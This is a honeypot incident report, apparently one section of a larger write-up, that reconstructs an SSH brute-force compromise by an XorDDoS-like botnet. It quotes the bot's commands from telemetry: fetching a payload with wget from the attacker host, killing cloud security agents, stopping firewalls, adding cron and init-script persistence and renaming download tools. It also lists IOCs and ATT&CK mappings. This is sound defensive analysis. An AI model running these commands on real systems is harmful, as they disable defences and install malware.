# 01. Attack: the bot arrived in 3 hours 28 minutes

> Timeline in UTC, reconstructed from auditd (`hp_exec` execve key), journald
> and the Wazuh archives. Every command below is a quote from telemetry, not
> a reconstruction from memory.

## Time to compromise

| Time (UTC) | Event |
|---|---|
| 2026-11-28 21:40 | VPS first boot, SSH open. Scanners find it within minutes: first foreign connection reset by `178.157.90.7` at 21:40:49 |
| 2026-11-28 22:00 | Honeypot armed: `root/123` |
| 2026-11-28 22:45:32 | First post-arming probe: `66.132.195.103`, preauth disconnect |
| 2026-11-28 22:45 → 2026-11-29 01:16 | Background noise: probes and failed logins from `189.191.59.66`, `23.132.164.184`, `200.55.245.154`, `80.94.92.234` and others |
| 2026-11-29 01:18:26–01:18:42 | **Bot #1 `62.60.130.148`: 5 failed password attempts** (dictionary run) |
| 2026-11-29 **01:28:41** | **Bot #1: `Accepted password for root`** — instant disconnect (connect-check) |
| 2026-11-29 **01:28:59** | **Bot #2 `195.20.19.69`: login + full payload deployment in one second** |
| 2026-11-29 01:29:00 | Telegram alert (rule 100300) on my phone, 18 s after bot #1 |

**TTC (time to compromise): 3 h 28 min** from arming, with a real (small)
dictionary run first: bot #1 needed five failed attempts over ten minutes
before `123` fell. Two bots hit within 18 seconds of each other — but only
bot #2 deployed a payload. Bot #1 logged in, disconnected, and never came
back; its family is unknown, so "two botnets" would be an overstatement.

## The bot's playbook (bot #2, `195.20.19.69`)

All of this executed in **~3 seconds** (auditd timestamps 1795915739–1795915743),
delivered as a single scripted SSH session. auditd recorded **86 successful
`execve` events** for the session (101 attempted, 15 failed; audit key
`hp_exec`, session 43).

### 1. Environment check
```
touch /dev/shm/test_exec && chmod +x /dev/shm/test_exec && rm -f /dev/shm/test_exec
```
"Can I execute from /dev/shm?" Classic staging-area test.

### 2. Kill the cloud provider's security agents
```
systemctl stop/disable/mask aegis        # Alibaba Cloud security
systemctl stop/disable/mask aliyun       # Alibaba Cloud monitor
systemctl stop/disable/mask YDService    # Tencent Cloud YunDun
systemctl stop/disable/mask tat_agent    # Tencent automation agent
chattr -R -i -a /usr/local/aegis/ /usr/local/qcloud/   # strip immutable flags
pkill -9 AliYunDun; pkill -9 YDService
```
The target list is Chinese cloud security tooling: this botnet's home turf is
cloud VMs, and it assumes the box may be an Alibaba/Tencent instance.

### 3. Download the payload (from the bot's own IP)
```
wget --no-check-certificate -q -T 60 http://195.20.19.69/new.php?type=x86_64 -O new.txt
chmod +x new.txt
```
`new.php?type=x86_64`: multi-arch loader. The earlier `uname -o/-r/-m` recon
picks the right binary.

### 4. Persistence + turf war
```
sed -i '/\/etc\/cron.hourly\/gcc.sh/d' /etc/crontab && echo '*/3 * * * * root /etc/cron.hourly/gcc.sh' >> /etc/crontab
mv /usr/bin/wget /usr/bin/good                        # hide download tools so
mv /usr/bin/curl /usr/bin/cool                        # OTHER bots can't fetch theirs
```
The cron line is the bot's own persistence (documented XorDDoS behaviour,
idempotent reinstall every run), not competitor eviction as first assumed.
The wget/curl renaming is the actual turf-war move: the next bot to land
here can't download its payload.

### 5. Drop the firewall
```
systemctl stop firewalld ufw
```

### 6. Install + persistence
```
/usr/bin/vynhnctmmd      # UPX-packed 32-bit static ELF, masquerades as "rpc.statd"
/usr/lib/libudev.so      # second 32-bit ELF, fake system library name
/etc/init.d/vynhnctmmd   # init script -> S90vynhnctmmd symlinks in ALL runlevels
                         # + generated systemd unit
```

### 7. The unexplained part

`/root/.bash_history` contains three `shutdown -h now` entries — but the file
carries no timestamps, and **no `shutdown` execution appears in auditd**. The
first version of this report attributed them to the bot; that was wrong. Who
ran them (an earlier actor, a hosting image artifact, something else) is
unknown. The audited bot session did not include them.

## Aftermath (snapshot at ~01:43 UTC, 14 minutes after deployment)

- `vynhnctmmd` (PID masquerading as `rpc.statd`, 0.0 % CPU) sits in
  **SYN-SENT** to a single C2, `141.98.10.192:1527`, unreachable — so the
  botnet is dormant: **no DDoS or mining activity observed**
- Installer cleaned itself (`new.txt` gone)
- `wget`/`curl` remain renamed. The box is "marked territory"
- The VPS was destroyed right after evidence capture, so this snapshot is
  the entire observation window — not the "T+3h" the first draft claimed

## IOCs

| Type | Value |
|---|---|
| Attacker (check) | `62.60.130.148`: AS215930 CIPHER OPERATIONS (LT, bulletproof) |
| Attacker (deployer) | `195.20.19.69`: AS201670 INFOTECH-GRUP (MD) |
| Scanner | `80.94.92.234`: AS47890 UNMANAGED LTD (RO) |
| C2 | `141.98.10.192:1527`: AS209605 UAB Host Baltic (LT) — the only C2 observed in `live_state.txt` |
| Payload URL | `http://195.20.19.69/new.php?type=x86_64` |
| File | `/usr/bin/vynhnctmmd` sha256 `03b8fa3c25f59d9f02657db3fe71295978bbc3eb1930c23615cd62eb7f1ab98c` |
| File | `/usr/bin/vynhnctmmd` md5 `571bf8f24d96ca5efa9b81a051b9f2bf` (UPX-packed ELF32, no section headers) |
| File | `/usr/lib/libudev.so` (fake lib, ELF32 static) |
| Persistence | `/etc/init.d/vynhnctmmd` + `S90vynhnctmmd` in rc1-5.d |
| Masquerade | argv[0] = `rpc.statd` |
| Strings | `POST / HTTP/1.`, arch list `ARM/PPC/x86`, partial `https://twilig…` |

## MITRE ATT&CK

| Tactic | Technique |
|---|---|
| Initial Access | T1078 Valid Accounts (weak password, internet-exposed SSH) |
| Execution | T1059.004 Unix Shell (scripted SSH session) |
| Command & Control | T1105 Ingress Tool Transfer (wget from payload server), T1071.001 Web (HTTP POST) |
| Persistence | T1037.004 Boot/Logon Init Scripts: RC Scripts; T1053.003 Cron (gcc.sh) |
| Defense Evasion | T1036 Masquerading (rpc.statd), T1027 Obfuscation (UPX), T1562.001 Impair Defenses (kills cloud agents, stops firewalls) |
| Discovery | T1082 System Information Discovery (uname -o/-r/-m) |
| Impact (family capability, not observed) | T1498 Network DoS — XorDDoS family purpose; C2 was unreachable and no attack traffic was seen during the capture window |
